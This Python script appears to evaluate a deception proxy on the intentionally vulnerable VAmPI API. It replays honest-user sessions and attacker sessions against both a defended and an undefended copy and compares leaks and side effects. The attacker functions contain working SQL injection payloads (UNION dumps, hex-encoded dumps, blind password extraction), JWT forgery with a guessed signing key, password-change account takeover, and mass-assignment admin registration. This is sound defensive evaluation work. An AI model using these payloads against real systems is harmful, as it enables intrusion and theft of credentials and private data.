"""
Own view on an application it was never tuned for (semester 8).

The same measure as tools/own_view_eval.py, on VAmPI (tools/vampi_stack.py). Every request goes twice: through the
proxy, and to an untouched copy that starts from the same database. For an attacker the second answer is the
loot without a defence; for an honest visitor any difference is a cost.

The visitors, the attacks and the declarations were committed before the first run, and adf/ was not
changed for it (docs/SEM8_PLAN.md, section 6). What the first run says is what to expect elsewhere.

    python -m tools.own_view_vampi --rehearse          # two untouched copies against each other: is the script right?
    python -m tools.own_view_vampi --sessions 12 --shards 4
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import os
import random
import re
import sqlite3
import statistics
import tempfile
import time
import urllib.parse
from collections import Counter
from concurrent.futures import ProcessPoolExecutor
from pathlib import Path

import httpx

from adf.decoy.twin import private_values
from tools.twin_stack import start_proxy
from tools import learnt_settings
from tools.vampi_stack import DATABASE, DIALECT, OWN_VIEW, PEOPLE, copies, proxy_env

DEV_SEED, FRESH_SEED = 850_000, 1_350_000
ATTACKER = PEOPLE[-1]
#: Whose password somebody else changes. Honest visitors never use these accounts.
VICTIMS = PEOPLE[-7:-1]
HONEST = PEOPLE[:-7]
_JWT = re.compile(r"eyJ[\w-]+\.[\w-]+\.[\w-]+")
_HEX = re.compile(r"\b(?:[0-9A-F]{2}){5,}\b")
_LAST_LOGIN: dict[str, float] = {}


def _at(path: str) -> str:
    return "/".join(urllib.parse.quote(p, safe="") for p in path.split("/"))


class Visitor:
    def __init__(self, proxy: str, plain: str, shop: str, facts: set[str], own: set[str], number: int = 0) -> None:
        self.http, self.plain, self.shop = (httpx.Client(base_url=u, timeout=20, trust_env=False) for u in (proxy, plain, shop))
        self.facts, self.own, self.number = facts, own, number
        self.pattern = re.compile("|".join(rf"(?<!\w){re.escape(f)}(?!\w)" for f in sorted(facts, key=len, reverse=True)))
        self.kept: dict[str, bool] = {}
        self.typed: set[str] = set()                # by an honest visitor: private from then on
        self.log: list[dict] = []

    def foreign(self, path: str, sent: str, text: str) -> set[str]:
        for h in _HEX.findall(text):
            text += "\n" + bytes.fromhex(h).decode("utf-8", "replace")
        found = set(self.pattern.findall(text)) - self.own
        if path in ("/users/v1", "/books/v1"):      # these two show names, addresses and titles to anybody, but no password or secret
            found -= self.listed
        if m := re.fullmatch(r"/users/v1/([\w.]+)", path):  # and this one the name and address of the person asked for
            found -= {x for p in self.people if p[0] == m[1] for x in p}
        return {f for f in found if f not in sent}  # what they typed themselves is not news to them

    listed: set[str] = set()
    people: list[tuple[str, str]] = []

    def __call__(self, method: str, path: str, **kw) -> httpx.Response:
        r, p = (c.request(method, _at(path), **kw) for c in (self.http, self.plain))
        sent = path + json.dumps(kw.get("json", ""), ensure_ascii=False)
        same = r.status_code == p.status_code and _content(r) == _content(p)
        self.log.append({"method": method, "path": re.sub(r"(?<=/v1/)(?!_debug|register|login)[^/]+", "X", path), "same": same,
                         "status": [r.status_code, p.status_code], "foreign": sorted(self.foreign(path, sent, r.text)),
                         "foreign_plain": sorted(self.foreign(path, sent, p.text)), "ms": r.elapsed.total_seconds() * 1000,
                         "where": None if same else f"{_JWT.sub('*', r.text)[:110]!r} instead of {_JWT.sub('*', p.text)[:110]!r}"})
        self.beside = p
        return r

    def signs_in(self, name: str, password: str) -> bool:
        # the same person signing in twice within a second gets the same token twice (tools/twin_eval.py, login)
        time.sleep(max(0.0, _LAST_LOGIN.get(name, 0.0) + 1.02 - time.monotonic()))
        self.signs_out()
        r = self("POST", "/users/v1/login", json={"username": name, "password": password})
        _LAST_LOGIN[name] = time.monotonic()
        for client, answer in ((self.http, r), (self.plain, self.beside)):
            if token := _JWT.search(answer.text):
                client.headers["Authorization"] = f"Bearer {token[0]}"
        return "Authorization" in self.http.headers

    def signs_out(self) -> None:
        for c in (self.http, self.plain):
            c.headers.pop("Authorization", None)

    def told(self, what: str, true: bool) -> None:
        self.kept[what] = true

    def accepted(self, name: str, password: str) -> bool:
        """By the application behind the proxy, asked directly."""
        return "auth_token" in self.shop.post("/users/v1/login", json={"username": name, "password": password}).text

    def close(self) -> None:
        for c in (self.http, self.plain, self.shop):
            c.close()


def _content(r: httpx.Response):
    text = _JWT.sub("*", r.text)
    try:
        return json.loads(text)
    except ValueError:
        return text


def _somebody(v: Visitor, kind: int):
    return HONEST[(v.number * 7 + kind) % len(HONEST)]


# -- honest visitors ----------------------------------------------------------

def _joins(v: Visitor, rng: random.Random) -> tuple[str, str, str]:
    n = rng.randint(100_000, 999_999)
    name, password, email = f"noor{n}", f"Quilt-{n}", f"noor.{n}@newcomer.test"
    v.typed |= {password, email, name}
    v("POST", "/users/v1/register", json={"username": name, "password": password, "email": email})
    return name, password, email


def looks_around(v: Visitor, rng: random.Random) -> None:
    for path in ("/", "/users/v1", "/books/v1", "/openapi.json", "/ui/", "/me", "/books/v1/A book nobody has"):
        v("GET", path)


def signs_in(v: Visitor, rng: random.Random) -> None:
    p = _somebody(v, 0)
    v.signs_in(p.name, p.password)
    v("GET", "/me")
    v("GET", "/books/v1")
    for title, _ in p.books:
        v("GET", f"/books/v1/{title}")


def looks_somebody_up(v: Visitor, rng: random.Random) -> None:
    v("GET", "/users/v1")
    for p in rng.sample(PEOPLE, 2):
        v("GET", f"/users/v1/{p.name}")
    v("GET", "/users/v1/nobody77")


def joins(v: Visitor, rng: random.Random) -> None:
    name, password, _ = _joins(v, rng)
    v.signs_in(name, password)
    v("GET", "/me")
    v("GET", f"/users/v1/{name}")
    v("GET", "/users/v1")
    v.told("the new account works in the application", v.accepted(name, password))


def adds_a_book(v: Visitor, rng: random.Random) -> None:
    p, n = _somebody(v, 1), rng.randint(100_000, 999_999)
    title, secret = f"Letters from Nainital {n}", f"for Rohan, page {n}"
    v.typed |= {title, secret}
    v.signs_in(p.name, p.password)
    v("POST", "/books/v1", json={"book_title": title, "secret": secret})
    mine = v("GET", f"/books/v1/{title}")
    v("GET", "/books/v1")
    v("POST", "/books/v1", json={"book_title": title, "secret": secret})
    v.told("their book and its secret can be read again", secret in mine.text)


def changes_address(v: Visitor, rng: random.Random) -> None:
    p, email = _somebody(v, 2), f"moved.{rng.randint(100_000, 999_999)}@newcomer.test"
    v.typed.add(email)
    v.signs_in(p.name, p.password)
    v("PUT", f"/users/v1/{p.name}/email", json={"email": email})
    v("GET", "/me")
    v("GET", f"/users/v1/{p.name}")
    v.told("the application has the new address", email in v.shop.get(f"/users/v1/{p.name}").text)


def changes_password(v: Visitor, rng: random.Random) -> None:
    name, old, _ = _joins(v, rng)
    new = f"Thimble+{rng.randint(1000, 9999)}&"
    v.typed.add(new)
    v.signs_in(name, old)
    v("PUT", f"/users/v1/{name}/password", json={"password": new})
    v.told("the new password works in the application", v.accepted(name, new))
    v.signs_in(name, new)
    v("GET", "/me")


def mistypes(v: Visitor, rng: random.Random) -> None:
    p = _somebody(v, 3)
    v.signs_in(p.name, p.password + "x")
    v.signs_in(p.name[:-1], p.password)
    v.signs_in(p.name, p.password)
    v("GET", "/me")


def name_is_taken(v: Visitor, rng: random.Random) -> None:
    n = rng.randint(100_000, 999_999)
    taken, password = rng.choice(PEOPLE).name, f"Satchel-{n}"
    v.typed |= {password, f"second.{n}@newcomer.test"}
    for name in (taken, f"free{n}"):
        v("POST", "/users/v1/register", json={"username": name, "password": password, "email": f"second.{n}@newcomer.test"})
    v.signs_in(f"free{n}", password)
    v("GET", "/me")


def fills_in_badly(v: Visitor, rng: random.Random) -> None:
    p = _somebody(v, 4)
    v("POST", "/users/v1/register", json={"username": f"half{rng.randint(1000, 9999)}", "password": "Halfway-1"})
    v.signs_in(p.name, p.password)
    v("PUT", f"/users/v1/{p.name}/email", json={"email": "not an address"})
    v("POST", "/books/v1", json={"book_title": "Without a secret"})
    v("GET", "/me")


def same_title(v: Visitor, rng: random.Random) -> None:
    """Has a book somebody else has too. The application allows each title once, for everybody."""
    p, other = _somebody(v, 5), rng.choice(VICTIMS)
    v.signs_in(p.name, p.password)
    v("POST", "/books/v1", json={"book_title": other.books[0][0], "secret": "my own copy, signed"})
    v("GET", "/books/v1")


def comes_back(v: Visitor, rng: random.Random) -> None:
    """Signs in, throws the cookies away and signs in again."""
    p = _somebody(v, 6)
    for _ in range(2):
        v.signs_in(p.name, p.password)
        v("GET", f"/books/v1/{p.books[0][0]}")
        for c in (v.http, v.plain):
            c.cookies.clear()


def administrator(v: Visitor, rng: random.Random) -> None:
    name, password, _ = _joins(v, rng)
    v.signs_in("admin", "pass1")
    v("GET", "/me")
    v("GET", "/users/v1")
    v("DELETE", f"/users/v1/{name}")
    v("GET", f"/users/v1/{name}")
    v.told("the account is gone from the application", not v.accepted(name, password))


# -- attackers: VAmPI's own list of weaknesses, and what needs no payload ------

def _inject(v: Visitor, sql: str) -> httpx.Response:
    return v("GET", f"/users/v1/zz' {sql}-- ")


def debug_page(v: Visitor, rng: random.Random) -> None:
    v("GET", "/users/v1/_debug")


def union_dump(v: Visitor, rng: random.Random) -> None:
    v("GET", "/users/v1/zz'")
    _inject(v, "UNION SELECT 1,group_concat(username),3,group_concat(password),5 FROM users")
    _inject(v, "UNION SELECT 1,group_concat(book_title),3,group_concat(secret_content),5 FROM books")


def encoded_dump(v: Visitor, rng: random.Random) -> None:
    _inject(v, "UNION SELECT 1,hex(group_concat(username)),3,hex(group_concat(password)),5 FROM users")
    _inject(v, "UNION SELECT 1,2,3,hex(group_concat(secret_content)),5 FROM books")


def blind(v: Visitor, rng: random.Random) -> None:
    """The start of somebody's password, one yes or no at a time: found or not found."""
    known, user = "", rng.randint(4, 30)
    for k in range(1, 6):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            yes = _inject(v, f"OR id=1 AND unicode(substr((SELECT password FROM users WHERE id={user}),{k},1))>{mid}").status_code == 200
            lo, hi = (mid + 1, hi) if yes else (lo, mid)
        known += chr(lo)
    v.learned = (user, known)


def book_walk(v: Visitor, rng: random.Random) -> None:
    """No payload: signs in and opens every book on the public list."""
    v.signs_in(ATTACKER.name, ATTACKER.password)
    v("GET", "/books/v1")
    titles = [b["book_title"] for b in v.beside.json()["Books"]]        # real ones, whatever we were shown
    for title in rng.sample(titles, 15):
        v("GET", f"/books/v1/{title}")


def forged_token(v: Visitor, rng: random.Random) -> None:
    """The key the application signs with is a word from a list."""
    b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
    for p in rng.sample(PEOPLE[:-1], 3):
        now = int(time.time())
        head = ".".join(b64(json.dumps(x).encode()) for x in ({"alg": "HS256", "typ": "JWT"}, {"exp": now + 60, "iat": now, "sub": p.name}))
        token = f"{head}.{b64(hmac.new(b'random', head.encode(), hashlib.sha256).digest())}"
        for c in (v.http, v.plain):
            c.headers["Authorization"] = f"Bearer {token}"
        v("GET", "/me")
        for title, _ in p.books:
            v("GET", f"/books/v1/{title}")


def takes_over(v: Visitor, rng: random.Random) -> None:
    """Changes somebody else's password, which the application lets anybody do, and signs in with it."""
    p = VICTIMS[v.number % len(VICTIMS)]
    v.signs_in(ATTACKER.name, ATTACKER.password)
    v("PUT", f"/users/v1/{p.name}/password", json={"password": "Stolen-1234"})
    v.signs_in(p.name, "Stolen-1234")
    v("GET", "/me")
    for title, _ in p.books:
        v("GET", f"/books/v1/{title}")


def makes_itself_admin(v: Visitor, rng: random.Random) -> None:
    n = rng.randint(100_000, 999_999)
    v("POST", "/users/v1/register", json={"username": f"root{n}", "password": f"Root-{n}", "email": f"root{n}@x.test", "admin": True})
    v.signs_in(f"root{n}", f"Root-{n}")
    v.own = v.own | {f"root{n}", f"Root-{n}", f"root{n}@x.test"}
    v("GET", "/me")
    v("GET", "/users/v1/_debug")
    for p in rng.sample(PEOPLE, 3):
        v("GET", f"/books/v1/{p.books[0][0]}")


def after_newcomers(v: Visitor, rng: random.Random) -> None:
    """Dumps what honest visitors typed in after the twin was made."""
    debug_page(v, rng)
    union_dump(v, rng)


BENIGN = {f.__name__: f for f in (looks_around, signs_in, looks_somebody_up, joins, adds_a_book, changes_address, changes_password, mistypes,
                                  name_is_taken, fills_in_badly, same_title, comes_back, administrator)}
ATTACKS = {f.__name__: f for f in (debug_page, union_dump, encoded_dump, blind, book_walk, forged_token, takes_over, makes_itself_admin)}


def run(first: int, sessions: int, seed: int, port: int, moves: bool, rehearse: bool) -> dict:
    rows: list[dict] = []
    with tempfile.TemporaryDirectory() as d, tempfile.TemporaryDirectory() as logs, copies(Path(d), port) as (started, plan):
        folder = Path(d)
        conn, fake = sqlite3.connect(folder / "source.sqlite"), sqlite3.connect(folder / "twin.sqlite")
        # `admin` is also the name of a field in every answer about an account, so it proves nothing
        facts = set(private_values(conn, plan)) - {"admin"}
        Visitor.people = conn.execute("SELECT username, email FROM users").fetchall()
        Visitor.listed = {x for p in Visitor.people for x in p} | {t for (t,) in conn.execute("SELECT book_title FROM books")}
        stored, invented = (dict(c.execute("SELECT id, password FROM users")) for c in (conn, fake))
        at = [f"http://127.0.0.1:{port + k}" for k in range(4)]
        if rehearse:
            at[3], at[0] = at[0], at[0]         # the real application itself where the proxy would be
        proxy = None if rehearse else start_proxy(learnt_settings.settings(
            proxy_env(folder, port, ADF_LOGGING__LOG_DIR=logs, ADF_LOGGING__LABEL_DIR=logs, ADF_CONTAINMENT__OWN_VIEW_MOVES_SUSPECTS=str(moves).lower()),
            DIALECT, OWN_VIEW, live=started[0].home / "app" / DATABASE))
        mine = {ATTACKER.name, ATTACKER.email, ATTACKER.password, *(x for b in ATTACKER.books for x in b)}
        try:
            def session(stream: str, kind: str, act, i: int, facts=facts) -> Visitor:
                # what an honest visitor may see of others is not judged here, only whether anything changed for them
                v = Visitor(at[3], at[2], at[0], facts, mine if stream == "attack" else facts, i)
                v("GET", "/")
                act(v, random.Random(f"{seed}:{kind}:{i}"))
                row = {"stream": stream, "kind": kind, "requests": v.log, "kept": v.kept, "sid": v.http.cookies.get("adf_sid")}
                if hasattr(v, "learned"):
                    user, got = v.learned
                    row["read"] = "real" if stored[user].startswith(got) else "invented" if invented[user].startswith(got) else "neither"
                rows.append(row)
                v.close()
                return v
            typed: set[str] = set()
            for stream, kinds in (("benign", BENIGN), ("attack", ATTACKS)):
                for i in range(first, first + sessions):
                    for kind, act in kinds.items():
                        v = session(stream, kind, act, i)
                        typed |= v.typed
            for i in range(first, first + sessions):
                session("attack", "after_newcomers", after_newcomers, i, facts=facts | typed)
        finally:
            if proxy:
                proxy.terminate()
                proxy.wait(10)
        actions: dict[str, set[str]] = {}
        why: dict[str, str] = {}
        notes: Counter = Counter()
        for f in Path(logs).glob("proxy.*.jsonl"):
            for line in f.open(encoding="utf-8"):
                r = json.loads(line)
                actions.setdefault(r["session"]["session_id"], set()).add(r["decision"]["action"])
                notes[r["run"]["notes"]] += 1
                if "contained" in r["run"]["notes"]:
                    why.setdefault(r["session"]["session_id"], r["run"]["notes"])
        for r in rows:
            r["why"], r["diverted"] = why.get(r["sid"], ""), "divert" in actions.get(r.pop("sid"), ())
        return {"rows": rows, "notes": dict(notes)}


def summarise(rows: list[dict]) -> dict:
    out: dict = {"attack": {}, "benign": {}}
    for stream, kind in dict.fromkeys((r["stream"], r["kind"]) for r in rows):
        mine = [r for r in rows if (r["stream"], r["kind"]) == (stream, kind)]
        asked = [q for r in mine for q in r["requests"]]
        s = out[stream][kind] = {"sessions": len(mine), "suspected": sum(r["diverted"] for r in mine)}
        if stream == "attack":
            for name in ("foreign", "foreign_plain"):
                s[name] = sum(len({f for q in r["requests"] for f in q[name]}) for r in mine)
        else:
            s["unchanged"] = f"{sum(q['same'] for q in asked)}/{len(asked)}"
        if reasons := Counter(r["why"] for r in mine if r["why"]):
            s["why"] = dict(reasons)
        for what in {w for r in mine for w in r["kept"]}:
            s[what] = f"{sum(r['kept'].get(what, False) for r in mine)}/{len(mine)}"
        if any("read" in r for r in mine):
            s["blind_reading_ended_with"] = dict(Counter(r["read"] for r in mine))
    honest = [q for r in rows if r["stream"] == "benign" for q in r["requests"]]
    out["foreign"], out["foreign_undefended"] = (sum(k[n] for k in out["attack"].values()) for n in ("foreign", "foreign_plain"))
    out["honest_unchanged"] = f"{sum(q['same'] for q in honest)}/{len(honest)}"
    out["honest_unchanged_share"] = round(sum(q["same"] for q in honest) / len(honest), 4)
    out["honest_ms_median"] = round(statistics.median(q["ms"] for q in honest), 1)
    differ: dict[str, list] = {}
    for r in rows:
        for q in r["requests"] if r["stream"] == "benign" else ():
            if not q["same"]:
                differ.setdefault(f"{r['kind']}: {q['method']} {q['path']} {q['status'][0]}/{q['status'][1]}", [0, q["where"]])[0] += 1
    out["honest_differences"] = differ
    return out


def main() -> None:
    ap = argparse.ArgumentParser(description="Own view on VAmPI: leaks and honest cost.")
    ap.add_argument("--sessions", type=int, default=4, help="per kind of visitor")
    ap.add_argument("--shards", type=int, default=1, help="this many separate sets of copies at once")
    ap.add_argument("--port", type=int, default=26000, help="and the nine after it, for every shard")
    ap.add_argument("--rehearse", action="store_true", help="no proxy: both answers come from untouched copies")
    ap.add_argument("--nobody-moved", action="store_true", help="the meter's verdict is logged and moves nobody")
    ap.add_argument("--fresh-seeds", action="store_true", help="kept aside for a reported run; use them once")
    ap.add_argument("--learnt", default="", metavar="DIR", help="what adf.protect has found, instead of the settings written by hand")
    ap.add_argument("--out", default="data/eval/own_view_vampi_dev.json")
    args = ap.parse_args()
    learnt_settings.use(args.learnt)
    if args.fresh_seeds and os.path.exists(args.out):
        raise SystemExit(f"{args.out} exists: the reported run is made once.")
    if args.sessions % args.shards:
        raise SystemExit("--sessions must be a multiple of --shards")
    seed, each, started = FRESH_SEED if args.fresh_seeds else DEV_SEED, args.sessions // args.shards, time.time()
    with ProcessPoolExecutor(args.shards) as pool:
        jobs = [pool.submit(run, k * each, each, seed, args.port + 10 * k, not args.nobody_moved, args.rehearse) for k in range(args.shards)]
        parts = [j.result() for j in jobs]
    rows = [r for p in parts for r in p["rows"]]
    result = {"seed": seed, "sessions_per_kind": args.sessions, "suspects_moved": not args.nobody_moved, "rehearsal": args.rehearse,
              "summary": summarise(rows), "notes": dict(sum((Counter(p["notes"]) for p in parts), Counter())), "rows": rows}
    for q in (q for r in rows for q in r["requests"]):
        q["foreign_plain"], q["ms"] = len(q["foreign_plain"]), round(q["ms"], 1)
    print(json.dumps({k: v for k, v in result.items() if k != "rows"}, indent=1, ensure_ascii=False))
    if not args.rehearse:
        Path(args.out).write_text(json.dumps(result, separators=(",", ":"), ensure_ascii=False) + "\n", encoding="utf-8")
        print(f"wrote {args.out}")
    print(f"{time.time() - started:.0f}s")


if __name__ == "__main__":
    main()
